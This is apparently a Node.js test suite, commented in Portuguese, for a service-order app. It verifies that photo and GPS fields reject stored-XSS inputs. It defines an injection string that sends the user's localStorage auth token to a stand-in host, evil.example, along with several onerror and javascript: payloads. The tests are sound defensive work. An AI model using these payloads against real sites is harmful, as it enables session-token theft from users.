// Fotos são exibidas em <img src="..."> e em onclick="verFoto('...')".
// Uma "foto" que não seja data URI de imagem vira XSS armazenado no
// navegador de quem abrir a O.S. — o servidor só aceita data:image/...;base64.
const { test, describe, before, after } = require('node:test');
const assert = require('node:assert/strict');
const { temBanco, subirServidor, FOTO, GPS } = require('./helpers');
const { fotoValida, fotosValidas } = require('../regras');

const MALICIOSA = "x');fetch('//evil.example/'+localStorage.os_token);('";

describe('fotoValida', () => {
  test('aceita data URI de imagem em base64', () => {
    assert.equal(fotoValida(FOTO), true);
    assert.equal(fotoValida('data:image/png;base64,iVBORw0KGgo='), true);
  });
  test('recusa qualquer outra coisa', () => {
    for (const v of [MALICIOSA, 'javascript:alert(1)', 'data:text/html;base64,PHNjcmlwdD4=',
                     "data:image/jpeg;base64,AAAA');alert(1);//", 'https://x/y.jpg', 42, null]) {
      assert.equal(fotoValida(v), false, String(v));
    }
  });
  test('fotosValidas aceita vazio, uma ou várias', () => {
    assert.equal(fotosValidas(undefined), true);
    assert.equal(fotosValidas(null), true);
    assert.equal(fotosValidas([]), true);
    assert.equal(fotosValidas([FOTO, FOTO]), true);
    assert.equal(fotosValidas([FOTO, MALICIOSA]), false);
  });
});

describe('endpoints recusam foto que não é imagem', { skip: !temBanco && 'defina TEST_DATABASE_URL' }, () => {
  let t, seinfra, equipe;

  before(async () => {
    t = await subirServidor();
    seinfra = await t.criarUsuario('seinfra');
    equipe = await t.criarUsuario('equipe', { empresa: 'Empresa A', equipe_nome: 'Equipe 1' });
  });
  after(async () => { if (t) await t.fechar(); });

  test('abrir O.S. com foto de abertura maliciosa → 400', async () => {
    const r = await t.api('POST', '/api/ordens', seinfra.token, { endereco: 'Rua B', fotoAbertura: [MALICIOSA] });
    assert.equal(r.status, 400);
    const r2 = await t.api('POST', '/api/ordens', seinfra.token, { endereco: 'Rua B', fotosPdf: [MALICIOSA] });
    assert.equal(r2.status, 400);
  });

  test('abrir O.S. com foto válida continua funcionando', async () => {
    const r = await t.api('POST', '/api/ordens', seinfra.token, { endereco: 'Rua B', fotoAbertura: [FOTO] });
    assert.equal(r.status, 200);
  });

  test('importação em lote com foto maliciosa → 400', async () => {
    const r = await t.api('POST', '/api/ordens/importar', seinfra.token, { ordens: [{ endereco: 'Rua C', fotoAbertura: MALICIOSA }] });
    assert.equal(r.status, 400);
  });

  test('editar O.S. com foto maliciosa → 400', async () => {
    const id = await t.criarOS({ status: 'aberta' });
    const r = await t.api('PUT', `/api/ordens/${id}`, seinfra.token, { fotoAbertura: [MALICIOSA] });
    assert.equal(r.status, 400);
    const r2 = await t.api('PUT', `/api/ordens/${id}`, seinfra.token, { fotoConclusao: MALICIOSA });
    assert.equal(r2.status, 400);
  });

  test('início, pausa e troca de foto em campo com foto maliciosa → 400', async () => {
    const dir = await t.criarOS({ status: 'direcionada', empresa: 'Empresa A', equipe: 'Equipe 1' });
    assert.equal((await t.api('POST', `/api/ordens/${dir}/registrar-inicio`, equipe.token, { foto: MALICIOSA, gps: GPS })).status, 400);
    const exe = await t.criarOS({ status: 'em_execucao', empresa: 'Empresa A', equipe: 'Equipe 1' });
    assert.equal((await t.api('POST', `/api/ordens/${exe}/pausar`, equipe.token, { foto: MALICIOSA, gps: GPS, motivo: 'chuva' })).status, 400);
    assert.equal((await t.api('POST', `/api/ordens/${exe}/atualizar-foto`, equipe.token, { tipo: 'inicio', foto: MALICIOSA, gps: GPS })).status, 400);
    assert.equal((await t.api('POST', `/api/ordens/${exe}/registrar-fim`, equipe.token, { foto: MALICIOSA, gps: GPS })).status, 400);
    assert.equal((await t.lerOS(exe)).status, 'em_execucao');
  });

  test('rotas de campo recebem UMA foto: lista é recusada', async () => {
    const dir = await t.criarOS({ status: 'direcionada', empresa: 'Empresa A', equipe: 'Equipe 1' });
    assert.equal((await t.api('POST', `/api/ordens/${dir}/registrar-inicio`, equipe.token, { foto: [FOTO, FOTO], gps: GPS })).status, 400);
    const exe = await t.criarOS({ status: 'em_execucao', empresa: 'Empresa A', equipe: 'Equipe 1' });
    assert.equal((await t.api('POST', `/api/ordens/${exe}/pausar`, equipe.token, { foto: [FOTO], gps: GPS, motivo: 'chuva' })).status, 400);
    assert.equal((await t.api('POST', `/api/ordens/${exe}/atualizar-foto`, equipe.token, { tipo: 'inicio', foto: [FOTO, FOTO], gps: GPS })).status, 400);
    assert.equal((await t.api('POST', `/api/ordens/${exe}/registrar-fim`, equipe.token, { foto: [FOTO, FOTO], gps: GPS })).status, 400);
  });

  test('fluxo de campo com fotos válidas continua funcionando', async () => {
    const id = await t.criarOS({ status: 'direcionada', empresa: 'Empresa A', equipe: 'Equipe 1' });
    assert.equal((await t.api('POST', `/api/ordens/${id}/registrar-inicio`, equipe.token, { foto: FOTO, gps: GPS })).status, 200);
    assert.equal((await t.api('POST', `/api/ordens/${id}/pausar`, equipe.token, { foto: FOTO, gps: GPS, motivo: 'chuva' })).status, 200);
    assert.equal((await t.api('POST', `/api/ordens/${id}/retomar`, equipe.token, { foto: FOTO, gps: GPS })).status, 200);
    assert.equal((await t.api('POST', `/api/ordens/${id}/registrar-fim`, equipe.token, { foto: FOTO, gps: GPS })).status, 200);
    assert.equal((await t.lerOS(id)).status, 'aguardando_gestor');
  });
});

// O GPS também é exibido na tela e na impressão: só aceita "lat,lng".
describe('gpsValido', () => {
  const { gpsValido } = require('../regras');
  test('gpsValido aceita coordenadas e recusa o resto', () => {
    assert.equal(gpsValido('-7.115000,-34.863000'), true);
    assert.equal(gpsValido('-7.1, -34.8'), true);
    for (const v of ['<img src=x onerror=alert(1)>', '-7.1,-34.8<b>', 'abc', '', null, '999,999']) {
      assert.equal(gpsValido(v), false, String(v));
    }
  });
});

describe('gps', { skip: !temBanco && 'defina TEST_DATABASE_URL' }, () => {
  let t, equipe;
  before(async () => {
    t = await subirServidor();
    equipe = await t.criarUsuario('equipe', { empresa: 'Empresa A', equipe_nome: 'Equipe 1' });
  });
  after(async () => { if (t) await t.fechar(); });

  test('início, fim, pausa e troca de foto com GPS malicioso → 400', async () => {
    const ruim = '<img src=x onerror=alert(1)>';
    const dir = await t.criarOS({ status: 'direcionada', empresa: 'Empresa A', equipe: 'Equipe 1' });
    assert.equal((await t.api('POST', `/api/ordens/${dir}/registrar-inicio`, equipe.token, { foto: FOTO, gps: ruim })).status, 400);
    const exe = await t.criarOS({ status: 'em_execucao', empresa: 'Empresa A', equipe: 'Equipe 1' });
    assert.equal((await t.api('POST', `/api/ordens/${exe}/pausar`, equipe.token, { foto: FOTO, gps: ruim, motivo: 'chuva' })).status, 400);
    assert.equal((await t.api('POST', `/api/ordens/${exe}/atualizar-foto`, equipe.token, { tipo: 'inicio', foto: FOTO, gps: ruim })).status, 400);
    assert.equal((await t.api('POST', `/api/ordens/${exe}/registrar-fim`, equipe.token, { foto: FOTO, gps: ruim })).status, 400);
  });
});

// Fotos gravadas antes da validação (ex.: "data:," de uma exportação de canvas
// que falhou) não podem travar a edição: a tela reenvia a lista inteira.
describe('fotos antigas já gravadas', { skip: !temBanco && 'defina TEST_DATABASE_URL' }, () => {
  let t, seinfra;
  before(async () => {
    t = await subirServidor();
    seinfra = await t.criarUsuario('seinfra');
  });
  after(async () => { if (t) await t.fechar(); });

  test('reenviar uma foto antiga inválida junto com uma nova válida é aceito', async () => {
    const id = await t.criarOS({ status: 'aberta' });
    await t.pool.query(`UPDATE ordens_servico SET foto_abertura = 'data:,' WHERE id = $1`, [id]);
    const r = await t.api('PUT', `/api/ordens/${id}`, seinfra.token, { fotoAbertura: ['data:,', FOTO] });
    assert.equal(r.status, 200);
  });

  test('uma foto nova inválida continua sendo recusada', async () => {
    const id = await t.criarOS({ status: 'aberta' });
    await t.pool.query(`UPDATE ordens_servico SET foto_abertura = 'data:,' WHERE id = $1`, [id]);
    const r = await t.api('PUT', `/api/ordens/${id}`, seinfra.token, { fotoAbertura: ['data:,', MALICIOSA] });
    assert.equal(r.status, 400);
  });
});
